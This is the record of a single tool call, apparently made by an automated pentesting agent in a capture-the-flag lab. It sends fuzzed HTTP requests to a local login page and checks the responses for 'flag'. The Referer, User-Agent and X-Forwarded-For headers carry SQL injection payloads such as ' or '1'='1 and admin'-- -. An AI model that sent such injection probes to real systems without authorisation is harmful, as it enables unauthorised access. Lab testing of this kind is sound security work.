# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":5,"fuzztag":true,"headers":{"Referer":"{{params(r)}}","User-Agent":"{{params(u)}}","X-Forwarded-For":"127.0.0.1' or '1'='1"},"keyword":"flag","max-requests":6,"url":"http://127.0.0.1:32882/login.php","variables":{"r":["' or '1'='1","http://127.0.0.1:32882/home.php'"],"u":["admin'-- -","Mozilla/5.0 (compatible; admin' or '1'='1)"]}},"identifier":"header_injection_probe"}
```

